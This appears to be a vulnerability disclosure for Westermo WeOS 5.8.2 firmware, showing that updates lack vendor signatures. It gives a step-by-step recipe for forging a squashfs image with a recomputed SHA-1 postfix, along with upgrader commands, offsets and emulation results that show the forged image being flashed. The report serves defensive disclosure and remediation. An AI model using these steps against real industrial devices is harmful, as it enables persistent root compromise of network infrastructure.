# Westermo WeOS 5.8.2 — firmware images are not vendor-signed: a rebuilt squashfs with a recomputed SHA-1 postfix is accepted and flashed, and `upgrade force` disables even that check

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature) |
| CVSS 3.1 | 7.5 `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Affected firmware | `westermo_fw_weos_v5_8_2.zip` → `WeOS-5.8.2.pkg` (WeOS 5.8.2-1, package ships the Coronet and Dagger platform images) |
| SHA-256 | `1f45db4d4328ad212dae31910bd1bef40412cdff157e5c30d0208175f3f87d04` |
| Vendor | Westermo |
| Firmware ID | B10-10 |
| Report date | 2026-12-29 |

## CVE Submission Summary
Westermo WeOS 5.8.2 performs no cryptographic vendor-signature verification on firmware updates, allowing an attacker-controlled image with a recomputed SHA-1 postfix to be accepted and written to flash. Unmodified vendor binaries confirmed this in full-system emulation, where a rebuilt image passed all checks and was flashed.

- **Affected Product & Firmware:** Westermo WeOS 5.8.2-1 (`WeOS-5.8.2.pkg` in `westermo_fw_weos_v5_8_2.zip`, SHA-256 `1f45db4d…f3f87d04`); package ships Coronet (PowerPC) and Dagger (armel) images (Redfox/Lynx/Viper/Wolverine families are listed in the release scope by shared layout).
- **Vulnerability Type & CWE:** CWE-347 (Improper Verification of Cryptographic Signature); related CWE-295/CWE-319 (plain FTP/TFTP fetch) and CWE-913/CWE-732 (`postinst` run as root). CVSS 3.1: 7.5 (`CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H`).
- **Vulnerable Component / Function:** `libmtdhelper.so.0` (`mtd_verify_image`, `check_squashfs`, `check_squashfs_crc`, `squashfs_get_signature`, `mtd_image_is_deb`) and `/bin/upgrade` (`dpkg -i`, `-n`/`--no-checks`).
- **Attack Vector & Preconditions:** On-path attacker or spoofed/compromised FTP/TFTP upgrade server while an administrator initiates an upgrade; alternatively an authenticated admin/CLI user uploading a forged file or using `upgrade force`.
- **Confirmed Impact:** Persistent arbitrary root code execution via a forged squashfs flashed to `Linux_backup` (read-back SHA-256 matched the forged image and the planted marker file was present), or immediate root command execution through a malicious `.pkg` `postinst`.

## Summary
The WeOS 5.8.2 upgrader (`/bin/upgrade`, `libmtdhelper.so.0`) never verifies a vendor signature. A firmware image
is accepted when its size fits the partition, when the SHA-1 of its squashfs data equals a 20-byte digest stored
**in the same file**, and when two plaintext files inside the image (`boot/signature/family`, `boot/signature/product`)
equal strings taken from the image already on flash. All three values are under the attacker's control, so a
rebuilt root filesystem with a recomputed digest is indistinguishable from a genuine release. `.pkg` packages are
accepted after an `!<arch>` magic test only and installed with `dpkg -i`, which runs the package's `postinst` as
root. The CLI keyword `force` (`--no-checks`) skips even the weak checks. Images are fetched over plain FTP/TFTP.
This was confirmed in full-system QEMU: the unmodified vendor upgrader downloaded an auditor-built image from a
fake upgrade server, reported `ID: OK`, `Size: OK`, `CRC: OK` and wrote it to the `Linux_backup` partition.

## Vulnerability Details
Notation: `D` = `upgrade/Dagger/Standard/WeOS-dagger-5.8.2.bin` (armel, the emulated platform), `C` =
`upgrade/Coronet/Standard/WeOS-coronet-5.8.2.bin` (PowerPC). Offsets are file offsets inside the squashfs rootfs.

1. **Integrity = self-referential, unkeyed SHA-1.** `WeOS-<family>-<version>.bin` is squashfs data of
   `bytes_used` bytes, then `SHA-1(data)` (20 bytes), then zero padding. Recomputed on the server:
   `C`: 22,758,759 bytes → `31bcff930a5f1ba5f5b0069bd2effdb33c8e9faa`; `D`: 16,294,999 bytes →
   `42cd9645b6fb931d84518b373fbf0abc3c530737` — both equal to the stored postfix. The verifier
   `check_squashfs_crc` (`D: lib/libmtdhelper.so.0` @0x4d18, `C` @0x58d0) copies `bytes_used` from the
   superblock (offset 40), calls `crypto_sha1(image, bytes_used, digest)` and compares 20 bytes of `digest`
   with `image[bytes_used..bytes_used+20]`. No key, no trust anchor; the caller is `check_squashfs`
   (`D` @0x4fbc, `C` @0x5b84), reached from `mtd_verify_image` (`D` @0x338c, `C` @0x40bc).
   It is a working check against corrupted files, but not against anyone who can write the file.

   ![image](image/1.png)

2. **"Image signature" = plaintext platform strings.** `check_squashfs` loop-mounts the image at
   `/tmp/mtdflash` and `squashfs_get_signature` (`D` @0x486c, `C` @0x53dc) reads `%s/boot/signature/family`
   and `%s/boot/signature/product` (`D`: `Dagger`, `Standard`; no newline, no key). They are compared with the
   "Signature on flash" (`squashfs_get_flash_partition_signature`, log `%s: Signature on flash: %s`,
   `ERROR: Could not get current signature from flash`) — i.e. with the same kind of plaintext file of the
   image already on the device, not with a hardware-bound value. Failure text: `ID: Failed, expected '%s',
   got '%s'!`.

3. **No asymmetric cryptography in the update chain.** The libraries that verify and flash images
   (`libmtdhelper.so.0`, `libboot.so.0`) import only `crypto_sha1` (plain SHA-1 from `libsys.so.0`), and no
   updater binary (`upgrade`, `pkg-filter`, `chkimg`, `mtd-chksum`, `libsys.so.0`, `clish`, `index.cgi`)
   imports an `RSA_`/`EVP_`/`PEM_`/`X509` symbol. The rootfs does ship OpenSSL, but only TLS/VPN/DNS tools
   link it.

   ![image](image/2.png)

4. **Packages: magic test, then `dpkg -i`.** `mtd_verify_image` tests squashfs first; otherwise
   `mtd_image_is_deb` (`D` @0x264c, `C` @0x317c: `strncmp(buf, "!<arch>", 8)`) makes it return type 5 with success without
   looking at the content. `/bin/upgrade` then runs `system("dpkg -i %s")` (`D` 0x31e8, `C` 0x34b8).
   `dpkg` is busybox; the package's `postinst` runs as root, and `upgrade` exits 0 even when `dpkg` reports a `postinst` failure. The vendor `postinst` (113 lines) ends with
   `exec upgrade -P $nofail $debug $quiet -r $mtd_device $image`, which verifies and flashes the squashfs
   member that `pkg-filter` extracted to `/upgrade/<family>/<product>/`.

   ![image](image/3.png)

5. **Documented bypass switch.** `/bin/upgrade` accepts `-n, --no-checks  Disable image validation, CRC
   calculation etc.` (`D` 0x281d, `C` 0x2aed). With it, `mtd_verify_image` logs `User requested --no-checks,
   will ignore error checks.` and returns 0 whatever the checks found. `clish` exposes it as the `force`
   keyword of `upgrade [force] <pri|sec|boot> <[URI://][ADDRESS[:PORT]/]FILE | ADDRESS FILE>`; `libsys.so.0`
   builds the finit task `task [39] /bin/upgrade %s %s %s -L %s -R %s %s %s -- Upgrading` with `-n` as the
   third argument and its help says *"The "force" keyword can be used to bypass the image signature check."*
   Only the `Boot Loader` partition is excluded (`Cannot bypass signature check for boot loader.`).
   The switch needs CLI/SSH access; it matters because it turns a failed check into a flash, and because it is
   the documented way to recover from "Failed verifying signature" errors.

6. **Transport and version policy.** The legacy `ADDRESS FILE` form tries FTP first and falls back to TFTP
   (`Failed FTP download, trying TFTP ...`, `D` 0x2ee0) — both unauthenticated and unencrypted. The filtered
   `-f`/`--filtered` form requires a `<proto>://` URI (`ERROR: Invalid URI: %s, must be of form <proto>://server/file.ext`).
   Nothing in the chain compares versions, so an old or different release for the same family/product is accepted.

## Proof of Concept
Scripts: `poc/` (README there). All steps ran inside QEMU on the server; no real device or network was touched.

1. Unpack `WeOS-dagger-5.8.2.bin` (`unsquashfs`), add one file `boot/POC-B10-10.txt`, rebuild with
   `mksquashfs -all-root -no-xattrs -comp gzip -b 131072` (the vendor kernel has `CONFIG_SQUASHFS_ZLIB=y`).
2. `forged.bin` = squashfs data up to `bytes_used` + `SHA-1(data)` = `53206470794ecf07f243769bea7f21c7f0a32aee`
   + zero padding to 4 KiB — the layout of the vendor file. Size 19,546,112,
   SHA-256 `34ba0be75b3e6a057536bb8b94212ac65b832d4026948cee1fc2921900a1faad`.
3. `stale.bin` = identical squashfs data, but with the vendor's original postfix `42cd9645…` kept (the
   "tampered but digest not updated" negative control). Same size; SHA-256
   `a44888efb1c7d999962080664cc0f96dff3e46cf4a51239d2cd09e39b45a7cc1`.
4. Serve both from the "upgrade server" 10.0.2.2 (QEMU user-network TFTP, rooted at the auditor's directory).
5. In the guest, as the vendor CLI does, run the upgrader against the secondary partition (see next section).

## Impact
An attacker on the path of the upgrade transfer, or anyone controlling/spoofing the upgrade server while an
administrator upgrades, replaces the device operating system with arbitrary code that persists across reboots
and runs with full privileges on an industrial network device: complete loss of confidentiality, integrity and
availability of the switch/router and of the traffic it carries. An administrator cannot tell a forged file
from a genuine one because there is nothing genuine to verify; old releases can also be reinstalled.
`upgrade force` lets a CLI user flash an image that failed verification. CVSS 7.5
(`CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H`) scores the network path (AC:H: on-path position; UI:R: an
administrator must start the upgrade). If only an authenticated administrator uploading a file is counted:
7.2 `AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H`.

## Suggested Remediation
1. Sign every release image (squashfs and `.pkg`) with an offline vendor key (e.g. RSA-3072/ECDSA-P256 or
   Ed25519 over the SHA-256/SHA-384 of the image) and verify the signature in `mtd_verify_image` against a
   public key stored outside the replaceable image (barebox environment, OTP or the boot loader) before
   `dpkg -i` and before every `mtd_program_flash`; reject on failure with no override for the system partitions.
2. Verify packages before executing anything from them: check the signature of `data.tar.gz`/`control.tar.gz`
   before `dpkg -i`, and bind the boot loader to the same key so it refuses to boot unsigned partitions.
3. Fetch upgrades over an authenticated channel (HTTPS with certificate validation or signed URLs), add a
   version/anti-rollback policy, and remove or privilege-gate `--no-checks`.

## Emulation Verification
Level: **full-system QEMU** (no vendor binary patched). `qemu-system-arm` 10.2.1, TCG, `-M virt,highmem=off`,
`-cpu cortex-a15`, 512 MiB; vendor kernel `boot/zImage` (Linux 4.19.58-582) and vendor rootfs of the Dagger
image, mounted read-only from an emulated CFI flash initialised with the vendor image in both slots
(`mtdparts=0.flash:768k(Barebox),256k(BareboxEnv),56m(Linux_main),56m(Linux_backup),15m(Config)`);
vendor `/sbin/init` (finit) reached runlevel 3 (Mongoose on 80/443, `MTD primary/secondary CRC OK`). The
attacker's TFTP service: `-netdev user,id=n,tftp=<dir>,restrict=on,…`. An observer script started after
`switch_root` ran the vendor upgrader with the `ADDRESS FILE` argument form libsys builds for the CLI (host
launcher: `poc/run_poc.py`, guest commands: `poc/guest-poc.*`). Raw images, all checks enabled unless `-n`:

| Guest command (`/bin/upgrade`, unmodified) | Vendor output | Exit | `Linux_backup` after (SHA-256 of the first bytes) |
|---|---|---|---|
| `-b -R Linux_backup 10.0.2.2 forged.bin` (FTP refused → TFTP) | `Type: SquashFS`, `ID: OK (Dagger/Standard)`, `Size: OK`, `CRC: OK 0x53206470794ECF`, `Flashing /dev/mtd3 ... Done.` | 0 | `34ba0be7…1faad` = `forged.bin`; mounted image contains `boot/POC-B10-10.txt` |
| `-b -R Linux_backup 10.0.2.2 stale.bin` (control) | `CRC: Failed, expected 0x42CD9645B6FB93 got 0x53206470794ECF!`, `Failed verifying file CRC!` | 45 | unchanged |
| `-n -b -R Linux_backup 10.0.2.2 stale.bin` (= CLI `force`) | `CRC: Failed …`, `User requested --no-checks, will ignore error checks.`, `Flashing /dev/mtd3 ... Done.` | 0 | `a44888ef…a7cc1` = `stale.bin` |

![image](image/4_emulation.png)

![image](image/5_emulation.png)

So the check does reject a wrong digest, and is satisfied by any correctly computed one; the `force` path
flashes the rejected file byte-for-byte. `-b` (`--no-reboot`) was added only to keep the VM alive for the
read-back; the CLI flow is the same call without it. Without a session, `GET /?action=firmware` returned the
login form (HTTP 200, `class="loginform"`), so the Web upload needs an authenticated administrator. In a
separate run delivering a test `.pkg`, `/bin/upgrade` downloaded it and invoked `dpkg -i`, which started the
package's `postinst` before any content verification and then exited 0 when `postinst` returned non-zero. Full
logs are in `emulation_evidence/poc-run/`.

## References
- Firmware URL: https://www.westermo.com/-/media/Files/Firmware-history/westermo_fw_weos_v5_8_2.zip?rev=8a445fd8b94f42d6b6adceaefafeea5a&hash=06383973664D4F2A979622219EDDC7CB
- Firmware ID: B10-10
- Evidence: `emulation_evidence/` (base boot record) and `emulation_evidence/poc-run/` (PoC run)
